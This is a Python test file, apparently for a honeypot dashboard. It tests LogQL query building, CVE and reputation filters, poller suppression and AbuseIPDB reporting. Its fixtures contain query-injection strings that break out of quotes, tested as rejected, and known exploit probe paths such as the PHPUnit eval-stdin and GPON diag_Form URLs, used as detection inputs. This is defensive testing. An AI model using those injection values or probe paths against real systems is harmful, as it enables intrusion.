        for params in ({"type": "ssh"}, {"severity": "high"}, {"outcome": "failure"}, {"after": "1"}, {"technique": "exploit"}):
            with self.assertRaises(BadRequest, msg=params):
                API(loki, Mock(), collector).facets(params)

    def test_technique_and_cve_filters_and_read_time_labels(self):
        query, _, _ = event_query({"technique": "exploit,syn-scan", "cve": "CVE-2017-9841,CVE-2021-44228"}, time.time())
        self.assertIn('| technique=~"exploit|syn\\\\-scan"', query)
        self.assertIn('| cves=~"(.*,)?(CVE-2017-9841|CVE-2021-44228)(,.*)?"', query)
        for params in ({"technique": "nope"}, {"cve": "CVE-17-1"}, {"cve": 'CVE-2017-9841" or "'},
                       {"cve": "CVE-2017-9841,CVE-2017-9841"}, {"cve": "CVE-2017-9841,"}):
            with self.assertRaises(BadRequest, msg=params):
                event_query(params, time.time())
        old = {"id": "a", "type": "web", "kind": "http_probe", "ip": IP, "path": "/.git/config", "method": "GET", "status": 404}
        self.assertEqual({key: labelled(old)[key] for key in ("technique", "signature", "techniqueInferred")},
                         {"technique": "secrets", "signature": "secrets-vcs", "techniqueInferred": True})
        plex = {"id": "b", "type": "plex", "kind": "plex_probe", "ip": IP, "path": "/login/hostinfo.cgi", "method": "GET"}
        self.assertEqual(labelled(plex)["cves"], "CVE-2024-54763")
        self.assertEqual(described(labelled(plex))["cveInfo"]["CVE-2024-54763"]["published"], "2025-01-06")
        self.assertNotIn("cveInfo", described(old))
        self.assertEqual(labelled({**old, "technique": "exposure"})["technique"], "exposure", "stored labels win")
        self.assertNotIn("technique", labelled({**old, "path": "/ordinary"}))

    def test_cve_product_year_and_any_filters(self):
        def selector(**params):
            return event_query(params, time.time())[0]
        self.assertIn(' | cves!=""', selector(cve="any"))
        log4j = selector(platform="Apache", product="Log4j")
        self.assertIn('cves=~"(.*,)?(CVE-2021-44228|CVE-2021-45046)(,.*)?"', log4j)
        wordpress = selector(platform="WordPress", year="2024")
        self.assertIn("CVE-2024-11972", wordpress, "a plugin's CVE is under WordPress")
        self.assertNotIn("CVE-2022-0429", wordpress, "published in 2022")
        self.assertIn('cves=~"(.*,)?(CVE-2021-44228)(,.*)?"', selector(cve="CVE-2021-44228,CVE-2017-9841", product="Log4j",
                                                                       platform="Apache"), "chosen CVEs narrow the product")
        self.assertIn(' | cves="-"', selector(platform="No such platform"))
        self.assertIn("CVE-2026-57582", selector(year="unpublished"), "reserved, not yet published")
        self.assertNotIn("CVE-2021-44228", selector(year="unpublished"))
        self.assertNotIn("cves", selector(range="24h"))
        for params in ({"product": "Log4j"}, {"year": "21"}, {"year": "2021,x"}, {"platform": "A\nB"}, {"platform": "x" * 121}):
            with self.assertRaises(BadRequest, msg=params):
                event_query(params, time.time())

    def test_reputation_match_mirrors_the_pickers_and_needs_a_key(self):
        grades = {"high": ["1.2.3.4"], "medium": ["5.6.7.8"], "clean": ["2001:db8::1"], "reported": ["9.9.9.9", "1.2.3.4"]}
        matched = lambda value: {ip for ip in ("1.2.3.4", "5.6.7.8", "2001:db8::1", "9.9.9.9", "7.7.7.7")
                                 if reputation_match(value.split(","), grades)(ip)}
        self.assertEqual(matched("high,reported"), {"1.2.3.4", "9.9.9.9"})
        self.assertEqual(matched("unchecked"), {"9.9.9.9", "7.7.7.7"})  # Reporting doesn't grade an address.
        self.assertEqual(matched("medium"), {"5.6.7.8"})
        with self.assertRaises(BadRequest):
            reputation_match(["high"], None)
        for value in ("severe", "high,high"):
            with self.assertRaises(BadRequest, msg=value):
                event_query({"reputation": value}, time.time())
        self.assertNotIn("ip=~", event_query({"reputation": "high"}, time.time())[0])

    def test_reputation_events_are_filtered_in_python_across_bounded_pages(self):
        lines = [(str(1000 - i), {"id": str(i), "type": "ssh", "kind": "ssh_failure",
                                   "ip": "1.2.3.4" if i in (0, 299, 400, 598, 800) else "8.8.8.8"}) for i in range(1000)]
        calls = []

        def query_range(path, params):
            calls.append(params)
            if "query_range" not in path:
                at, seconds = int(params["time"]), int(re.search(r"\[(\d+)s\]", params["query"])[1])
                inside = [item for ns, item in lines if at - seconds * NANO < int(ns) <= at]
                return {"status": "success", "data": {"resultType": "vector", "result": [
                    {"metric": {"ip": ip}, "value": [1, str(sum(item["ip"] == ip for item in inside))]}
                    for ip in ("1.2.3.4", "8.8.8.8")]}}
            rows = [(ns, item) for ns, item in lines if params["start"] <= int(ns) < params["end"]]  # Loki's end is exclusive.
            rows = rows[:params["limit"]] if params["direction"] == "backward" else rows[::-1][:params["limit"]]
            return {"status": "success", "data": {"resultType": "streams", "result": [
                {"stream": {}, "values": [[ns, json.dumps(item)] for ns, item in rows]}]}}
        loki = Mock()
        loki.request.side_effect = query_range
        collector = Mock()
        grades = {"enabled": True, "grades": {"high": ["1.2.3.4"], "medium": [], "clean": [], "reported": []}}
        collector.request.side_effect = lambda path, params=None: grades if path == "/reputation/grades" else (
            {} if path == "/reputation" else {"ownTraffic": {"state": "ready", "networks": []}})
        api = API(loki, Mock(), collector)
        with patch("server.time.time", return_value=2000 / NANO), patch("server.SCAN_PAGE", 300), patch("server.SCAN_PAGES", 2):
            first = api.events({"reputation": "high"})
            # Two pages of 300 cover cursors 1000..403. Each page's boundary timestamp (701, then 402)
            # is read again whole: id 299 by the second page, id 598 by the next request.
            self.assertEqual([item["id"] for item in first["events"]], ["0", "299", "400"])
            self.assertTrue(first["more"])
            self.assertEqual(first["next"], "403")
            rest = api.events({"reputation": "high", "before": first["next"]})
            # The count says both are found, so the scan stops without reading the oldest page,
            # but still offers a cursor in case the count missed late-delivered events.
            self.assertEqual([item["id"] for item in rest["events"]], ["598", "800"])
            self.assertEqual(sum("direction" in params for params in calls), 3)
            self.assertTrue(rest["more"])
            calls.clear()
            end = api.events({"reputation": "high", "before": rest["next"]})
        self.assertEqual((end["events"], end["more"]), ([], False))
        self.assertEqual(len(calls), 1)  # Nothing left to match: only the count query runs.
        grades["grades"]["high"] = []
        calls.clear()
        self.assertEqual(api.events({"reputation": "high"})["events"], [])
        self.assertEqual(len(calls), 1)  # Nothing matches: only the count query runs.
        self.assertTrue(all("ip=~" not in params["query"] and '| ip="' not in params["query"] for params in calls))

    def test_facets_split_counts_by_reputation_only_with_a_key(self):
        loki = Mock()
        empty = {"status": "success", "data": {"resultType": "vector", "result": []}}
        counted = {"status": "success", "data": {"resultType": "vector", "result": [
            {"metric": {"type": "ssh", "verdict": "failure", "kind": "ssh_failure", "ip": ip}, "value": [1, "2"]}
            for ip in ("1.2.3.4", "5.6.7.8", "9.9.9.9", "7.7.7.7")]}}
        loki.request.side_effect = lambda path, params: empty if "sum by (cves)" in params["query"] else counted
        collector = Mock()
        grades = {"enabled": True, "grades": {"high": ["1.2.3.4"], "medium": [], "clean": ["5.6.7.8"], "reported": ["1.2.3.4", "9.9.9.9"]}}
        collector.request.side_effect = lambda path, params=None: grades if path == "/reputation/grades" else {
            "ownTraffic": {"state": "ready", "networks": []}}
        result = API(loki, Mock(), collector).facets({"range": "24h"})
        self.assertTrue(result["reputation"])
        self.assertCountEqual([(row["reputation"], row["reported"], row["count"]) for row in result["counts"]],
                              [("high", True, 2), ("clean", False, 2), ("unchecked", True, 2), ("unchecked", False, 2)])
        self.assertEqual(loki.request.call_count, 2)
        queries = [call.args[1]["query"] for call in loki.request.call_args_list]
        self.assertTrue(any("sum by (type,verdict,kind,technique,ip)" in query for query in queries))
        self.assertFalse(any("ip=~" in query for query in queries))
        grades = {"enabled": False}
        loki.request.reset_mock()
        counted = {"status": "success", "data": {"resultType": "vector", "result": [
            {"metric": {"type": "ssh", "verdict": "failure", "kind": "ssh_failure"}, "value": [1, "2"]}]}}
        result = API(loki, Mock(), collector).facets({"range": "24h"})
        self.assertFalse(result["reputation"])
        self.assertEqual(loki.request.call_count, 2)
        self.assertNotIn("reputation", result["counts"][0])
        self.assertTrue(any("sum by (type,verdict,kind,technique) " in call.args[1]["query"]
                            for call in loki.request.call_args_list))

    def test_saturated_timestamp_fails_instead_of_skipping(self):
        client = Mock()
        client.query.return_value = [(1, "line", {})] * 1000
        with self.assertRaises(UpstreamError):
            window(client, "{}", 1, 1)

    def test_recursive_log_windows_preserve_all_rows(self):
        client = Mock()
        client.query.side_effect = lambda query, start, end: [(i, str(i), {}) for i in range(start, min(end + 1, start + 1000))]
        self.assertEqual(len(window(client, "{}", 1, 2500)), 2500)

    def test_api_deduplicates_crash_replay_and_bounds_pages(self):
        item = {"id": "one", "type": "ssh", "kind": "ssh_probe", "ip": "100.100.1.2"}
        loki = Mock()
        loki.request.return_value = {"status": "success", "data": {"resultType": "streams", "result": [
            {"stream": {}, "values": [["123", json.dumps(item)], ["123", json.dumps(item)]]}
        ]}}
        collector = Mock()
        collector.request.return_value = {"ownTraffic": {"state": "ready", "networks": ["2001:4860:1::/64"]}}
        api = API(loki, Mock(), collector)
        events = api.events({"own": "1"})["events"]
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0]["origin"], "own")
        self.assertNotIn('origin!="own"', loki.request.call_args.args[1]["query"])
        self.assertEqual(loki.request.call_args.args[1]["limit"], 251)
        api.events({})
        query = loki.request.call_args.args[1]["query"]
        self.assertIn('origin!~"own|poller"', query)
        self.assertIn('ip != ip("100.64.0.0/10")', query)
        self.assertIn('ip != ip("2001:4860:1::/64")', query)

    def test_known_pollers_are_hidden_unless_requested_and_marked_when_shown(self):
        rows = [{"id": "legacy", "type": "game", "kind": "service_connection", "ip": "208.69.78.130", "port": 5205,
                 "origin": "external", "timestamp": 10},
                {"id": "burst", "type": "game", "kind": "service_connection", "ip": "208.69.78.130", "port": 5205,
                 "origin": "external", "timestamp": 40},
                {"id": "poll", "type": "game", "kind": "service_connection", "ip": "208.69.78.130", "port": 5205,
                 "origin": "external", "timestamp": 65},
                {"id": "other", "type": "game", "kind": "port_scan", "ip": "208.69.78.130", "port": 5205,
                 "origin": "external", "timestamp": 50},
                {"id": "retry", "type": "game", "kind": "service_connection", "ip": "208.69.78.130", "port": 5205,
                 "origin": "external", "timestamp": 90},
                {"id": "scan", "type": "game", "kind": "service_connection", "ip": "208.69.78.130", "port": 36676,
                 "origin": "external", "timestamp": 50},
                {"id": "new", "type": "game", "kind": "service_connection", "ip": "148.113.200.55", "port": 5205,
                 "origin": "poller", "timestamp": 90}]
        loki = Mock()
        loki.request.return_value = {"status": "success", "data": {"resultType": "streams", "result": [
            {"stream": {}, "values": [[str(100 + i), json.dumps(row)] for i, row in enumerate(rows)]}]}}
        status = {"ownTraffic": {"state": "ready", "networks": []}, "pollersStarted": 20,
                  "pollers": [{"ip": "208.69.78.130", "port": 5205, "since": 60, "confirmed": 80}]}
        collector = Mock()
        collector.request.side_effect = lambda path, *args: (
            {"148.113.200.55": {"score": 0}} if path == "/reputation" else status)
        api = API(loki, Mock(), collector)
        api.events({})
        query = loki.request.call_args.args[1]["query"]
        self.assertIn('origin!~"own|poller"', query)
        self.assertIn('| (ip != "208.69.78.130" or port != "5205" or kind !~ "service_connection|game_ping|hytale_rejected"'
                      ' or (timestamp >= 20.000000 and (timestamp < 55.000000 or timestamp >= 80.000000)))', query)
        events = {item["id"]: item for item in api.events({"pollers": "1"})["events"]}
        # Only unjudged polls are the poller's: from before classification, and its confirming
        # cadence. The collector judged everything else, such as an earlier burst, an attack.
        self.assertEqual({key: item["origin"] for key, item in events.items()},
                         {"legacy": "poller", "burst": "external", "poll": "poller", "other": "external",
                          "retry": "external", "scan": "external", "new": "poller"})
        self.assertEqual(poll_windows(100, 90, 200), ((None, 200),), "a cadence begun before classification")
        self.assertEqual(events["new"]["reputation"], {"score": 0}, "graded like the reputation filter sees it")
        query = loki.request.call_args.args[1]["query"]
        self.assertIn('origin!="own"', query)
        self.assertNotIn("208.69.78.130", query)
        for bad in ({"ip": '1.2.3.4" or ip != "', "port": 5205, "since": 60, "confirmed": 80},
                    {"ip": "1.2.3.4", "port": 5205, "since": 60, "confirmed": "nan"}, {"ip": "1.2.3.4", "port": 5205}):
            status["pollers"] = [bad]
            with self.assertRaises(UpstreamError):
                api.events({})
        with self.assertRaises(BadRequest):
            event_query({"pollers": "yes"}, 1000)

    def test_endlessh_time_totals_include_range_and_lifetime(self):
        prometheus = Mock()
        prometheus.request.return_value = {"status": "success", "data": {"result": [
            {"metric": {}, "value": [100, "120.75"]}]}}
        loki = Mock()
        def result(path, params):
            query = params["query"]
            if "start" in params:
                return {"status": "success", "data": {"resultType": "matrix", "result": [
                    {"metric": {}, "values": [[int(params["end"]) // 1_000_000_000, "3"]]}]}}
            values = [] if "sum by" in query else [{"metric": {}, "value": [100, "15.5" if "unwrap held" in query else "3"]}]
            return {"status": "success", "data": {"resultType": "vector", "result": values}}
        loki.request.side_effect = result
        collector = Mock()
        collector.request.return_value = {"ownTraffic": {"state": "ready", "networks": []},
            "trapping": {"through": 100, "seconds": 12, "connections": 2, "available": True, "since": 90,
                         "asOf": 100000, "opened": [0, 99000]}}
        with patch("server.time.time", return_value=100000):
            stats = API(loki, prometheus, collector).stats({})
        self.assertEqual(stats["trappedSeconds"], 15.5)
        self.assertEqual(stats["lifetimeTrappedSeconds"], 120.75)
        self.assertEqual(stats["trapping"]["seconds"], 12)
        # The session opened before the 24 h window counts from its start; the other counts whole.
        self.assertEqual(stats["trapping"]["windowSeconds"], 86400 + 1000)
        self.assertEqual(stats["trapping"]["windowConnections"], 1)
        self.assertNotIn("opened", stats["trapping"])
        closes = next(call.args[1]["query"] for call in loki.request.call_args_list if "unwrap held" in call.args[1]["query"])
        self.assertIn("subf .timestamp 13600.000000", closes)
        self.assertTrue(stats["available"])  # A valid empty window is zero, not a scrape failure.
        self.assertEqual(stats["sources"], 0)
        self.assertEqual(collector.request.call_args_list[-1].args, ("/reputation/summary", {"since": "13600"}))
        self.assertEqual(len(stats["timeline"]), 121)
        self.assertEqual(stats["timeline"][0][1], "0")
        self.assertEqual(float(stats["timeline"][-1][1]), 3)
        self.assertIn('origin="external"', prometheus.request.call_args.args[1]["query"])
        self.assertTrue(all("observedAt <= 100.000000" in call.args[1]["query"] for call in loki.request.call_args_list))


class FakeAbuseIPDB:
    def __init__(self):
        self.calls, self.replies = [], []

    def open(self, request, timeout):
        self.calls.append((request.get_method(), request.full_url, request.data))
        status, body, headers = self.replies.pop(0) if self.replies else (200, {"data": {"abuseConfidenceScore": 0}}, {})
        if status >= 400:
            raise HTTPError(request.full_url, status, "error", headers, io.BytesIO(json.dumps(body).encode()))
        response = Mock(status=status)
        response.read.return_value = json.dumps(body).encode()
        response.__enter__ = Mock(return_value=response)
        response.__exit__ = Mock(return_value=False)
        return response


class AbuseIPDBTests(unittest.TestCase):
    IP = "8.8.4.4"

    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.now = 1_800_000_000.0
        self.http = FakeAbuseIPDB()
        self.abuse = AbuseIPDB(Path(self.dir.name) / "a.sqlite", "key", clock=lambda: self.now, opener=self.http)
        self.addCleanup(self.dir.cleanup)
        self.addCleanup(self.abuse.db.close)

    def event(self, kind, ip=IP, origin="external", age=0):
        self.abuse.observe({"ip": ip, "kind": kind, "origin": origin, "timestamp": self.now - age})

    def drain(self):
        while self.abuse.work():
            pass

    def reports(self):
        return [call for call in self.http.calls if call[0] == "POST"]

    def test_threshold_and_delay_gate_a_fixed_comment_report(self):
        self.event("ssh_failure"); self.event("ssh_failure")
        self.now += REPORT_DELAY; self.drain()
        self.assertEqual(self.reports(), [])
        self.event("ssh_failure")
        self.drain()
        self.assertEqual(self.reports(), [], "a report waits for REPORT_DELAY")
        self.now += REPORT_DELAY; self.drain()
        (_, url, form), = self.reports()
        self.assertTrue(url.endswith("/report"))
        self.assertIn(b"categories=18%2C22", form)
        self.assertEqual(self.abuse.lookup([self.IP])[self.IP]["reportedAt"], self.now)
        for _ in range(3):
            self.event("ssh_failure")
        self.now += REPORT_DELAY; self.drain()
        self.assertEqual(len(self.reports()), 1, "at most one report a day per address")

    def test_successful_sign_in_cancels_a_queued_report(self):
        for _ in range(3):
            self.event("ssh_failure")
        self.event("ssh_accepted")
        self.now += REPORT_DELAY; self.drain()
        self.assertEqual(self.reports(), [])

    def test_own_private_old_and_unruled_events_are_not_reported(self):
        for _ in range(5):
            self.event("ssh_failure", origin="own")
            self.event("ssh_failure", ip="192.168.1.5")
            self.event("ssh_failure", ip="9.9.9.9", age=2 * 86400)
            self.event("service_connection", ip="1.0.0.1")
            self.event("port_scan", ip="1.0.0.2")
        self.now += REPORT_DELAY; self.drain()
        self.assertEqual(self.reports(), [])
        checked = {url.split("ipAddress=")[1].split("&")[0] for _, url, _ in self.http.calls}
        self.assertEqual(checked, {"9.9.9.9", "1.0.0.1", "1.0.0.2"})

    def test_one_guessed_ssh_username_is_reported_but_a_real_account_needs_repeats(self):
        for ip, reason in (("1.0.0.1", "Username does not exist"),
                           ("1.0.0.2", "Account is not permitted to log in over SSH"),
                           (self.IP, "Public key rejected")):
            self.abuse.observe({"ip": ip, "kind": "ssh_failure", "origin": "external", "timestamp": self.now,
                                "rejectionReason": reason})
        self.now += REPORT_DELAY; self.drain()
        sent = sorted(form for _, _, form in self.reports())
        self.assertEqual(len(sent), 2)
        self.assertTrue(all(b"categories=18%2C22" in form and b"guessed+username" in form for form in sent))
        self.assertEqual({self.abuse.lookup([ip])[ip].get("reportedAt") is not None for ip in ("1.0.0.1", "1.0.0.2")}, {True})

    def test_repeated_ssh_port_probes_and_login_form_rejections_are_reported(self):
        for _ in range(3):
            self.event("ssh_probe", ip="1.0.0.1")
            self.event("ssh_probe", ip="1.0.0.3")
        self.event("ssh_accepted", ip="1.0.0.3")
        for path in ["/login"] * 10 + ["/api/v1/auth/local"] * 9:
            for ip, method in (("1.0.0.2", "POST"), ("1.0.0.4", "GET")):
                self.abuse.observe({"ip": ip, "kind": "http_denied", "origin": "external", "timestamp": self.now,
                                    "method": method, "path": path})
        for _ in range(20):
            self.abuse.observe({"ip": self.IP, "kind": "http_denied", "origin": "external", "timestamp": self.now,
                                "method": "POST", "path": "/api/auth/refresh"})
        self.now += REPORT_DELAY; self.drain()
        sent = {form.split(b"&")[0]: form for _, _, form in self.reports()}
        self.assertEqual(set(sent), {b"ip=1.0.0.1", b"ip=1.0.0.2"})
        self.assertIn(b"categories=14%2C22", sent[b"ip=1.0.0.1"])
        self.assertIn(b"categories=18%2C21", sent[b"ip=1.0.0.2"])

    def test_one_endlessh_visit_is_reported_as_an_ssh_port_scan_unless_a_sign_in_follows(self):
        self.event("endlessh_open")
        self.event("endlessh_open", ip="1.0.0.1")
        self.event("ssh_accepted", ip="1.0.0.1")
        self.now += REPORT_DELAY; self.drain()
        (_, _, form), = self.reports()
        self.assertIn(b"ip=8.8.4.4", form)
        self.assertIn(b"categories=14%2C22", form)
        start = self.now
        self.now += 86401
        self.event("endlessh_open")
        self.now += REPORT_DELAY; self.drain()
        self.assertEqual(self.abuse.summary(start - 3600), {"reports": 2, "sources": 1})
        self.assertEqual(self.abuse.summary(start + 3600), {"reports": 1, "sources": 1})

    def test_lookups_are_cached_for_a_day(self):
        self.http.replies.append((200, {"data": {"abuseConfidenceScore": 87, "totalReports": 4, "numDistinctUsers": 2}}, {}))
        self.abuse.lookup([self.IP]); self.drain()
        self.assertEqual(self.abuse.lookup([self.IP])[self.IP]["score"], 87)
        self.drain()
        self.assertEqual(len(self.http.calls), 1)
        self.now += 86401
        self.abuse.lookup([self.IP]); self.drain()
        self.assertEqual(len(self.http.calls), 2)

    def test_grades_group_checked_and_reported_addresses(self):
        self.http.replies.append((200, {"data": {"abuseConfidenceScore": 87, "totalReports": 4, "numDistinctUsers": 2}}, {}))
        self.abuse.lookup([self.IP]); self.drain()
        self.assertEqual(self.abuse.grades(self.now)["high"], [self.IP])
        self.assertEqual(self.abuse.grades(self.now + 2 * 86400)["high"], [], "a stale answer cannot match newer events")

    def test_rate_limit_pauses_calls(self):
        self.http.replies.append((429, {}, {"Retry-After": "600"}))
        self.abuse.lookup([self.IP]); self.drain()
        self.assertEqual(self.abuse.status()["state"], "error")
        self.now += 300; self.drain()
        self.assertEqual(len(self.http.calls), 1)
        self.now += 301; self.drain()
        self.assertEqual(len(self.http.calls), 2)
        self.assertEqual(self.abuse.status()["state"], "ready")

    def test_duplicate_report_rejection_counts_as_reported(self):
        self.abuse.lookup([self.IP]); self.drain()
        for _ in range(2):
            self.event("http_probe")
        self.http.replies.append((422, {"errors": [{"detail": "already reported"}]}, {}))
        self.now += REPORT_DELAY; self.drain()
        self.assertIn("reportedAt", self.abuse.lookup([self.IP])[self.IP])

    def test_disabled_without_key(self):
        abuse = AbuseIPDB(Path(self.dir.name) / "b.sqlite", "", opener=self.http)
        self.addCleanup(abuse.db.close)
        abuse.observe({"ip": self.IP, "kind": "ssh_failure", "origin": "external", "timestamp": time.time()})
        self.assertEqual((abuse.lookup([self.IP]), abuse.work(), abuse.status()["state"]), ({}, False, "disabled"))
        self.assertEqual(self.http.calls, [])

    def web(self, line, ip=IP):
        item = parse_npm(line)
        self.abuse.observe({**item, "ip": ip, "origin": "external", "timestamp": self.now})

    def form(self):
        (_, _, form), = self.reports()
        return dict(parse_qsl(form.decode()))

    def test_one_exploit_attempt_is_reported_with_its_cve_and_no_path(self):
        self.web(npm_line("/GponForm/diag_Form?images/", method="POST"))
        self.now += REPORT_DELAY; self.drain()
        form = self.form()
        self.assertEqual(form["categories"], "15,21,23")
        comment = form["comment"]
        self.assertIn("(CVE-2018-10561, CVE-2018-10562)", comment)
        self.assertNotIn("GponForm", comment)
        self.assertNotIn("example.test", comment)

    def test_one_report_combines_everything_an_address_did_that_hour(self):
        for path in ("/.env", "/.git/config"):
            self.web(npm_line(path))
        self.web(npm_line("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", method="POST"))
        self.event("ssh_failure")
        self.now += REPORT_DELAY; self.drain()
        form = self.form()
        self.assertEqual(form["categories"], "15,21")
        comment = form["comment"]
        self.assertTrue(comment.startswith("Exploit attempt: PHPUnit"), comment)
        self.assertIn("credential, environment or source-control files", comment)
        self.assertEqual(self.abuse.db.execute("SELECT kind FROM reported").fetchone()[0], "web_exploit,web_secrets")

    def test_syn_sweeps_and_wrong_protocols_are_port_scans_but_udp_never_is(self):
        def flow(ip, port, protocol="tcp", **labels):
            item = parse_flow(json.dumps({"schema": "attacks-flow-v1", "ip": ip, "port": port, "sourcePort": 1,
                                          "protocol": protocol, **labels}), self.now)
            self.abuse.observe({**item, "origin": "external"})
        flow("1.0.0.1", 36676, handshake="reset", syn="raw")
        flow("1.0.0.1", 32400, handshake="unanswered", syn="raw")
        for _ in range(3):
            flow("1.0.0.2", 36676, handshake="reset", syn="raw")
        flow("1.0.0.3", 36676, handshake="data", payload="http", syn="os")
        flow("1.0.0.4", 36676, "udp", payload="dns")
        flow("1.0.0.5", 36676, handshake="data", payload="minecraft-status", syn="os")
        self.now += REPORT_DELAY; self.drain()
        sent = {form.split(b"&")[0]: form for _, _, form in self.reports()}
        self.assertEqual(set(sent), {b"ip=1.0.0.1", b"ip=1.0.0.3"})
        self.assertIn(b"categories=14&", sent[b"ip=1.0.0.1"])
        self.assertIn(b"HTTP+on+a+Minecraft+server+port", sent[b"ip=1.0.0.3"])

    def test_hits_from_before_rule_details_are_upgraded_in_place(self):
        path = Path(self.dir.name) / "old.sqlite"
        with closing(sqlite3.connect(path)) as db:
            db.executescript("CREATE TABLE hits (ip TEXT, kind TEXT, at REAL); INSERT INTO hits VALUES ('1.0.0.1','ssh_failure',1);")
        abuse = AbuseIPDB(path, "key", clock=lambda: self.now, opener=self.http)
        self.addCleanup(abuse.db.close)
        self.assertIn("detail", {row[1] for row in abuse.db.execute("PRAGMA table_info(hits)")})

if __name__ == "__main__":
    unittest.main()
